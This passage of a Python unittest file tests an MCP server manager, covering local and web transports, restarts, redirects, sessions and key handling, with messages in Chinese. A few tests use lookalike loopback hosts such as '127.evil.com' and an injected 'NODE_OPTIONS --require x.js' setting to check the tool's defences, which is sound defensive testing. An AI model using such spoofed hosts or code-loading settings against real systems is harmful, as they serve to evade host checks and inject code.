        link = self.all.link("本机")
        old, run = link.proc, link._run
        link._end()
        self.assertEqual(link.use("weather", {"city": "上海"})["content"][0]["text"], "上海：晴，1 天")
        link._sweep(run)  # whoever has read the first one comes to an end only now
        time.sleep(0.3)
        self.assertTrue(link.alive and link.proc is not old and old.poll() is not None)

    def test_it_dies_and_is_started_again(self):
        self.all.add(self.program(), "测试")
        link = self.all.link("本机")
        link.proc.kill()
        self.assertTrue(until(lambda: not self.all.running("本机"), 5))
        self.assertEqual(self.all.use("本机", "weather", {"city": "上海"})[0], True)
        self.assertIsNot(self.all.link("本机"), link)

    def test_it_offers_more_than_before(self):
        self.all.add(self.program("changes"), "测试")
        self.assertEqual(len(self.all.tools("本机")), len(own_servers.TOOLS))
        self.all.use("本机", "weather", {"city": "上海"})
        self.assertTrue(until(lambda: "new_one" in [t["name"] for t in self.all.tools("本机")], 5))
        self.assertIn("new_one", [t["name"] for t in self.all.row("本机")["tools"]])  # and is kept

    def test_the_mirror(self):
        """When npm cannot be reached it is asked once more by way of the Chinese one, and that is kept."""
        seen = []

        def how(row):
            seen.append(row["env"].get("npm_config_registry"))
            say = [] if seen[-1] else ["exit:1", "say:npm error code ETIMEDOUT\nnpm error network request failed"]
            return [sys.executable, ME, *say], own_tools.environment(row), str(self.tmp)
        row, = own_config.parse(server("a", command="npx", args=["-y", "made-up-package"]))
        with mock.patch.object(own_tools, "how", how):
            self.all.add(row, "测试")
        self.assertEqual(self.all.row("a")["env"], {"npm_config_registry": own_tools.NPM_MIRROR})
        self.assertEqual(set(seen), {None, own_tools.NPM_MIRROR})


class WebTests(Case):
    def test_every_kind(self):
        for words in (["json"], ["events"], ["json", "session"], ["events", "session"], ["old"], ["json", "moved"]):
            with self.subTest(words):
                kept = self.all.add(self.web(*words), "测试")
                self.assertEqual((len(kept["tools"]), kept["old"]), (len(own_servers.TOOLS), words == ["old"]))
                self.assertEqual(self.all.use("网上", "weather", {"city": "上海"}), (True, "上海：晴，1 天"))
                self.assertEqual(self.all.use("网上", "broken", {}), (False, "余额不足"))
                self.all.remove("网上")

    def test_what_is_known_of_it_is_wrong(self):
        """An address that looks like the other kind; a configuration that calls it the other kind."""
        row = self.web("json")
        for wrong in ({"url": row["url"].replace("/mcp", "/sse")}, {"old": True}):
            self.assertIs(self.all.add({**row, **wrong}, "测试")["old"], False, wrong)
            self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])
        self.assertIs(self.all.add({**self.web("old"), "old": False}, "测试")["old"], True)
        self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])

    def test_the_old_kind_that_answers_right_there(self):
        self.all.add(self.web("old", "direct"), "测试")
        self.assertEqual(self.all.use("网上", "weather", {"city": "上海"}), (True, "上海：晴，1 天"))

    def test_a_key(self):
        for words, more in ((["json"], {"Authorization": "Bearer abc12345"}), (["old"], {"Authorization": "Bearer abc12345"}), (["json"], {"at": "?key=abc12345"}), (["old"], {"at": "?key=abc12345"})):
            self.all.add(self.web(*words, "key:abc12345", **more), "测试")
            self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])
            self.all.remove("网上")

    def test_moved_within_its_own_place(self):
        """/mcp -> /mcp/, http -> https: with everything that was sent."""
        self.refused("要转到别的地方，没有跟过去", self.web("json", "moved:303"))  # that would be another question
        for code in ("301", "302", "307", "308"):
            self.all.add(self.web("json", f"moved:{code}", "key:abc12345", Authorization="Bearer abc12345"), "测试")
            self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0], code)

    def test_an_answer_that_is_too_big(self):
        """It is said at once, and what comes next is not touched by it."""
        for words in (["json"], ["events"], ["old"]):
            self.all.add(self.web(*words), "测试")
            began = time.monotonic()
            with mock.patch.object(mcp_links, "MOST", 300), self.assertRaisesRegex(Refused, "做完了，可是给回来的东西太大"):
                self.all.use("网上", "add_note", {"text": "x" * 400})
            self.assertLess(time.monotonic() - began, 5, words)
            self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0], words)
            self.all.remove("网上")
        with mock.patch.object(mcp_links, "MOST", 300):
            self.refused("给回来的东西太大，没有收", self.web("json"))  # its tools alone are

    def test_a_key_in_what_it_says_is_cut_out_whole(self):
        """The sentence is shortened after the key was taken out of it: no half of it is left at the end."""
        for before in range(180, 206, 5):
            said = self.refused("不认这个请求（400）", self.web("json", "status:400", "say:" + "x" * before + f" Authorization=Bearer {MADE_UP}", Authorization=f"Bearer {MADE_UP}"))
            self.assertNotIn(MADE_UP[:6], said)

    def test_a_call_that_broke_off(self):
        self.all.add(self.web("json"), "测试")
        for status, words in (("502", "做到一半出错了（502），没有给回结果。它可能已经做了"), ("400", "不认这个请求（400）"), ("401", "它要 key"), ("429", "等一会儿（429）")):
            self.site.how["status"] = status
            with self.assertRaisesRegex(Refused, words) as e:
                self.all.use("网上", "add_note", {"text": "x"})
            self.assertIs("可能已经做了" in str(e.exception), status == "502")

    def test_two_that_find_the_session_ended(self):
        """The first to notice opens another one; the second does not lose its call by that."""
        self.all.add(self.web("json", "session", "late"), "测试")
        self.site.sessions.clear()
        got = []
        threads = [threading.Thread(target=lambda i=i: got.append(self.all.use("网上", "add_note", {"text": str(i)}))) for i in range(3)]
        [t.start() for t in threads]
        [t.join(20) for t in threads]
        self.assertEqual(sorted(got), [(True, f"记下了：{i}") for i in range(3)])
        self.assertEqual(sorted(m["params"]["arguments"]["text"] for m in self.site.seen if m.get("method") == "tools/call"), ["0", "1", "2"])  # each of them once
        self.assertEqual(len(self.site.sessions), 1)

    def test_why_it_cannot_be_reached(self):
        for words, said in ((["json", "key:abc12345"], "它要 key.*401"), (["oauth"], "OAuth"), (["html"], "是网页"), (["status:404"], "404.*抄全了没有"), (["status:500"], "127.0.0.1 出错了（500）"),
                            (["status:429", "say:too many"], "等一会儿（429）。它说：too many"), (["status:402"], "余额不够"), (["json", "away"], "example.invalid.*没有跟过去"), (["old", "elsewhere"], "example.invalid.*没有跟过去"),
                            (["new_only"], "更新的 MCP 协议")):
            self.refused(said, self.web(*words))
        self.refused("key 不对", self.web("json", "key:abc12345", Authorization="Bearer other678"))
        gone = self.web("json")
        self.site.close()
        self.refused("连不上 127.0.0.1", gone)

    def test_the_key_goes_nowhere_else(self):
        self.refused("没有跟过去", self.web("json", "away", Authorization="Bearer abc12345"))
        self.assertEqual({h["host"] for h in self.site.heads}, {self.site.url.split("/")[2]})

    def test_stopped(self):
        for words in (["hang"], ["hang", "old"]):
            stop = threading.Event()
            threading.Timer(0.4, stop.set).start()
            began = time.monotonic()
            with self.assertRaises(Stopped):
                self.all.add(self.web(*words), "测试", stop)
            self.assertTrue(0.3 < time.monotonic() - began < 3, words)
        for words in (["json"], ["events"], ["old"]):
            self.all.add(self.web(*words), "测试")
            stop = threading.Event()
            threading.Timer(0.4, stop.set).start()
            began = time.monotonic()
            with self.assertRaises(Stopped):
                self.all.use("网上", "slow", {"seconds": 5}, stop)
            self.assertLess(time.monotonic() - began, 3, words)
            self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0], words)
            self.all.remove("网上")

    def test_stopped_while_the_old_kind_does_not_even_take_it(self):
        self.all.add(self.web("old", "stuck"), "测试")
        stop = threading.Event()
        threading.Timer(0.3, stop.set).start()
        began = time.monotonic()
        with self.assertRaises(Stopped):
            self.all.use("网上", "weather", {"city": "上海"}, stop)
        self.assertLess(time.monotonic() - began, 2)

    def test_the_old_kind_at_another_path(self):
        self.all.add(self.web("old", "slash"), "测试")
        self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])

    def test_encrypted(self):
        """What is ours of it: here without the encryption itself."""
        row = self.web("json", "key:abc12345", Authorization="Bearer abc12345")
        with mock.patch.object(mcp_links.http.client.HTTPSConnection, "connect", mcp_links.http.client.HTTPConnection.connect):
            self.all.add({**row, "url": row["url"].replace("http:", "https:")}, "测试")
            self.assertEqual(self.all.use("网上", "weather", {"city": "上海"}), (True, "上海：晴，1 天"))

    def test_which_version_is_spoken(self):
        self.all.add(self.web("json", "strict"), "测试")
        self.assertEqual([h.get("mcp-protocol-version") for h in self.site.heads[-1:]], [mcp_links.SPOKEN])
        self.assertNotIn("no version", [m.get("method") for m in self.site.seen])  # also with the note that we are ready

    def test_the_same_place(self):
        for a, b, yes in (("http://a.com/x", "http://a.com:80/y", True), ("https://a.com", "https://A.com:443/", True), ("http://a.com", "https://a.com/", True),
                          ("http://a.com:8080/", "https://a.com/", False), ("https://a.com", "http://a.com", False), ("https://a.com", "https://b.a.com", False)):
            self.assertIs(mcp_links.same_place(a, b), yes, (a, b))
        self.assertEqual([mcp_links.loopback(h) for h in ("localhost", "127.0.0.1", "::1", "127.evil.com", "127.0.0.1.evil.com")], [True, True, True, False, False])

    def test_why_nobody_answered(self):
        import socket
        import ssl
        import urllib.error
        for e, words in ((urllib.error.URLError(socket.gaierror(11001, "getaddrinfo failed")), "没有联网"), (urllib.error.URLError(ConnectionRefusedError(10061, "refused")), "没有在运行"),
                         (OSError("[WinError 10061] x"), "没有在运行"), (TimeoutError("timed out"), "等了很久"), (urllib.error.URLError(ssl.SSLCertVerificationError("CERTIFICATE_VERIFY_FAILED")), "证书不对"),
                         (urllib.error.URLError(OSError("Tunnel connection failed: 403")), "代理"), (ConnectionResetError(10054, "reset"), "连接断了")):
            self.assertIn(words, str(mcp_links._unreached(e)))

    def test_a_session_that_has_ended(self):
        for words in ((), ("forgets:400",)):  # what the standard wants, and what many servers do
            self.all.add(self.web("json", "session", *words), "测试")
            self.site.sessions.clear()  # the server was started anew
            self.assertEqual(self.all.use("网上", "weather", {"city": "上海"}), (True, "上海：晴，1 天"))
            self.assertEqual(len(self.site.sessions), 1)

    def test_the_old_kind_has_forgotten_us(self):
        """The stream looks open to us, as after this computer slept; the server knows nothing of it any more."""
        self.all.add(self.web("old"), "测试")
        self.site.streams.clear()
        self.assertEqual(self.all.use("网上", "weather", {"city": "上海"}), (True, "上海：晴，1 天"))
        self.assertEqual(len(self.site.streams), 1)

    def test_a_note_that_it_takes_its_time_over(self):
        with mock.patch.object(mcp_links, "ANSWER_S", 60.0):
            began = time.monotonic()
            self.all.add(self.web("old", "slow_note"), "测试")
            self.assertLess(time.monotonic() - began, 9)
        self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])

    def test_the_old_kind_hangs_up(self):
        self.all.add(self.web("old"), "测试")
        for q in self.site.streams.values():
            q.put(None)  # the server closes the stream
        self.assertTrue(until(lambda: not self.all.running("网上"), 5))
        self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])

    def test_not_by_way_of_a_proxy_to_this_computer(self):
        with mock.patch.dict(os.environ, {"HTTP_PROXY": "http://127.0.0.1:9", "http_proxy": "http://127.0.0.1:9"}):
            self.all.add(self.web("json"), "测试")
        self.assertTrue(self.all.running("网上"))


class KeptTests(Case):
    def test_off_on_and_removed(self):
        self.all.add(self.program(), "测试")
        self.all.switch("本机", False)
        self.assertEqual((self.all.row("本机")["on"], self.all.running("本机")), (False, False))
        self.all.switch("本机", True)
        self.all.check("本机")
        self.assertTrue(self.all.running("本机"))
        self.all.ask_first("本机", False)
        self.assertIs(self.all.row("本机")["ask"], False)
        self.all.remove("本机")
        self.assertEqual((self.all.rows(), self.all.running("本机")), ([], False))
        for what in (lambda: self.all.remove("本机"), lambda: self.all.switch("本机", True), lambda: self.all.use("本机", "x", {})):
            with self.assertRaisesRegex(Refused, "没有「本机」"):
                what()

    def test_the_same_name_again(self):
        self.all.add(self.program(env={"NOTE_KEY": "sk-0123456789abcdef"}), "测试")
        self.all.ask_first("本机", False)
        first = self.all.link("本机")
        self.all.add(self.program(env={"NOTE_KEY": "sk-9876543210fedcba"}), "第二次")
        row, = self.all.rows()
        self.assertEqual((row["from"], row["ask"]), ("第二次", False))  # what was chosen for it stays, also with another key
        self.assertTrue(until(lambda: not first.alive, 5))
        with self.assertRaises(Refused):
            self.all.add(self.program("exit:1"), "第三次")
        self.assertEqual((self.all.rows()[0]["from"], self.all.rows()[0]["ask"]), ("第二次", False))  # the new one does not work: the old one stays
        self.all.add(self.program("warn"), "第三次")
        self.assertIs(self.all.rows()[0]["ask"], True)  # another program under its name: that one was never let off
        self.all.ask_first("本机", False)
        self.all.add(self.web("json", name="本机"), "第四次")
        self.assertIs(self.all.rows()[0]["ask"], True)

    def test_the_same_server(self):
        one = {"kind": "web", "url": "https://a.cn/mcps/weather/sse", "headers": {"Authorization": "Bearer one-0123456789"}}
        for other, yes in (({**one, "headers": {"Authorization": "Bearer other-9876543210"}}, True), ({**one, "headers": {}}, False), ({**one, "headers": {**one["headers"], "X-Mode": "write"}}, False),
                           ({**one, "url": "https://a.cn/mcps/send-mail/sse"}, False), ({**one, "url": "http://a.cn/mcps/weather/sse"}, False), ({**one, "url": "https://b.cn/mcps/weather/sse"}, False),
                           ({**one, "url": one["url"] + "?mode=all"}, False), (self.program(), False)):  # many a site has very many of them side by side
            self.assertIs(own_tools.same(one, other), yes, other)
        keyed = [{"kind": "web", "url": f"https://a.cn/mcp?key={k}", "headers": {}} for k in ("0123456789abcdef", "fedcba9876543210")]
        self.assertTrue(own_tools.same(*keyed))
        here, there = self.program(cwd="C:/a"), self.program(cwd="C:/b")
        self.assertEqual((own_tools.same(here, dict(here)), own_tools.same(here, there), own_tools.same(here, self.program())), (True, False, False))
        self.assertTrue(own_tools.same(self.program(), self.program(env={"npm_config_registry": own_tools.NPM_MIRROR})))  # which we have put there ourselves
        self.assertTrue(own_tools.same(self.program("--key", "sk-0123456789abcdef0123456789"), self.program("--key", "sk-9876543210fedcba9876543210")))

    def test_other_settings_make_it_another_one(self):
        one = self.program(env={"NOTE_KEY": "sk-0123456789abcdef", "FOLDER": "D:/a"})
        for env, yes in (({"NOTE_KEY": "sk-other-0123456789", "FOLDER": "D:/a"}, True), ({"FOLDER": "D:/a"}, False), ({"FOLDER": "D:/b"}, False), ({"FOLDER": "D:/a", "NODE_OPTIONS": "--require x.js"}, False)):
            self.assertIs(own_tools.same(one, self.program(env=env)), yes, env)

    def test_changed_while_it_is_being_started(self):
        real, made = self.all._try, []
        for change, words, runs in ((lambda: self.all.switch("本机", False), "刚刚改过", False), (lambda: self.all.put("本机", {"KEY": "new-98765432"}), "刚刚改过", True),
                                    (lambda: self.all.add(self.program("warn"), "又一次"), "刚刚改过", True), (lambda: self.all.remove("本机"), "没有「本机」", False)):
            self.all.add(self.program(env={"KEY": "old-12345678"}), "测试")
            self.all._drop("本机")
            made.clear()

            def slow(*args):
                got = real(*args)
                made.append(got[0])
                if len(made) == 1:
                    change()
                return got
            with mock.patch.object(self.all, "_try", slow), self.assertRaisesRegex(Refused, words):
                self.all.link("本机")
            self.assertEqual((made[0].alive, self.all.running("本机")), (False, runs))  # nobody is left behind
            if runs:
                self.assertIs(self.all.link("本机"), made[1])
                self.assertNotIn("old-12345678", json.dumps(self.all.row("本机")))

    def test_given_up_while_it_is_being_started(self):
        """Switched off or removed: whoever is just connecting to it does not go on for minutes."""
        for over, words in ((lambda: self.all.switch("本机", False), "刚刚改过或者停用了"), (lambda: self.all.remove("本机"), "刚刚改过或者停用了")):
            self.all.add(self.program(f"starts:{self.tmp / 'started'}"), "测试")
            self.all._drop("本机")
            self.all._change("本机", args=[ME, "silent", f"starts:{self.tmp / 'started'}"])
            threading.Timer(0.8, over).start()
            began = time.monotonic()
            with self.assertRaisesRegex(Refused, words):
                self.all.link("本机")
            self.assertLess(time.monotonic() - began, 5)
            self.assertFalse(self.all.running("本机"))
            for pid in map(int, (self.tmp / "started").read_text().split()):
                self.assertTrue(until(lambda: not alive(pid), 5))
        self.all.add(self.program(), "测试")
        self.all.switch("本机", False)
        with self.assertRaisesRegex(Refused, "「本机」停用着"):
            self.all.link("本机")

    def test_all_of_them_closed_at_once(self):
        for i in range(5):
            self.all.add(self.program("stays", name=f"第{i}"), "测试")
        began = time.monotonic()
        self.all.close()
        self.assertLess(time.monotonic() - began, 4)

    def test_another_key(self):
        self.all.add(self.web("json", "key:abc12345", Authorization="Bearer abc12345"), "测试")
        self.site.how["key"] = "new98765"
        with self.assertRaisesRegex(Refused, "key 不对"):
            self.all.use("网上", "weather", {"city": "上海"})
        with self.assertRaisesRegex(Refused, "key 不对"):
            self.all.put("网上", {"Authorization": "wrong"})
        self.assertEqual(self.all.row("网上")["headers"], {"Authorization": "Bearer abc12345"})
        self.all.put("网上", {"Authorization": " new98765 "})
        self.assertEqual(self.all.row("网上")["headers"], {"Authorization": "Bearer new98765"})
        self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])
        for fields, words in (({"Authorization": ""}, "还差"), ({"Other": "x"}, "没有 Other"), ({"Authorization": "钥匙"}, "不能用的字")):
            with self.assertRaisesRegex(Refused, words):
                self.all.put("网上", fields)

    def test_another_key_in_its_address(self):
        self.all.add(self.web("json", "key:abc12345-6789-0000", at="?key=abc12345-6789-0000&x=1"), "测试")
        field, = own_tools.fields_of(self.all.row("网上"))
        self.assertEqual((field["label"], field["secret"], field["shown"]), ("key", True, "…0000"))
        self.site.how["key"] = "new98765"
        self.all.put("网上", {field["id"]: "new98765"})
        self.assertTrue(self.all.row("网上")["url"].endswith("/mcp?key=new98765&x=1"))
        self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])

    def test_another_key_on_its_command_line(self):
        self.all.add(self.program("--api-key", MADE_UP, f"--header=Authorization: Bearer {MADE_UP}x"), "测试")
        first, second = own_tools.fields_of(self.all.row("本机"))
        self.assertEqual([(f["label"], f["secret"]) for f in (first, second)], [("api-key", True), ("Authorization", True)])
        self.all.put("本机", {second["id"]: "Bearer other-1", first["id"]: "other-2"})
        self.assertEqual(self.all.row("本机")["args"], [ME, "--api-key", "other-2", "--header=Authorization: Bearer other-1"])
        self.assertTrue(self.all.running("本机"))
        self.all.switch("本机", False)
        self.all.put("本机", {first["id"]: "other-3"})  # tried out, and off again
        self.assertEqual((self.all.row("本机")["on"], self.all.row("本机")["args"][2], self.all.running("本机")), (False, "other-3", False))

    def test_it_is_not_there_later(self):
        self.all.add(self.web("json"), "测试")
        self.site.how["status"] = "500"
        self.all._drop("网上")
        with self.assertRaisesRegex(Refused, "出错了"):
            self.all.use("网上", "weather", {"city": "上海"})
        self.assertIn("出错了", self.all.row("网上")["problem"])
        del self.site.how["status"]
        self.assertTrue(self.all.use("网上", "weather", {"city": "上海"})[0])
        self.assertEqual(self.all.row("网上")["problem"], "")

    def test_two_at_once_open_it_once(self):
        self.all.add(self.program(), "测试")
        self.all._drop("本机")
        got, made = [], []
        real = mcp_links.Program

        def counted(*args):
            made.append(1)
            return real(*args)
        with mock.patch.object(own_tools.mcp_links, "Program", counted):
            threads = [threading.Thread(target=lambda: got.append(self.all.use("本机", "weather", {"city": "上海"}))) for _ in range(6)]
            [t.start() for t in threads]
            [t.join() for t in threads]
        self.assertEqual((len(got), all(ok for ok, _ in got), len(made)), (6, True, 1))

    def test_not_used_for_a_while(self):
        self.all.add(self.program(), "测试")
        self.all.tidy()
        self.assertTrue(self.all.running("本机"))
        self.all.link("本机").used -= own_tools.IDLE_S + 1
        self.all.tidy()
        self.assertFalse(self.all.running("本机"))
        self.assertTrue(self.all.use("本机", "weather", {"city": "上海"})[0])  # and is there again when it is wanted


def alive(pid: int) -> bool:
    import ctypes
    k = ctypes.WinDLL("kernel32", use_last_error=True)
    k.OpenProcess.restype = ctypes.c_void_p
    h = k.OpenProcess(0x1000 | 0x100000, False, pid)
    if not h:
        return False
    try:
        return k.WaitForSingleObject(ctypes.c_void_p(h), 0) == 258
    finally:
        k.CloseHandle(ctypes.c_void_p(h))


if __name__ == "__main__":
    unittest.main()
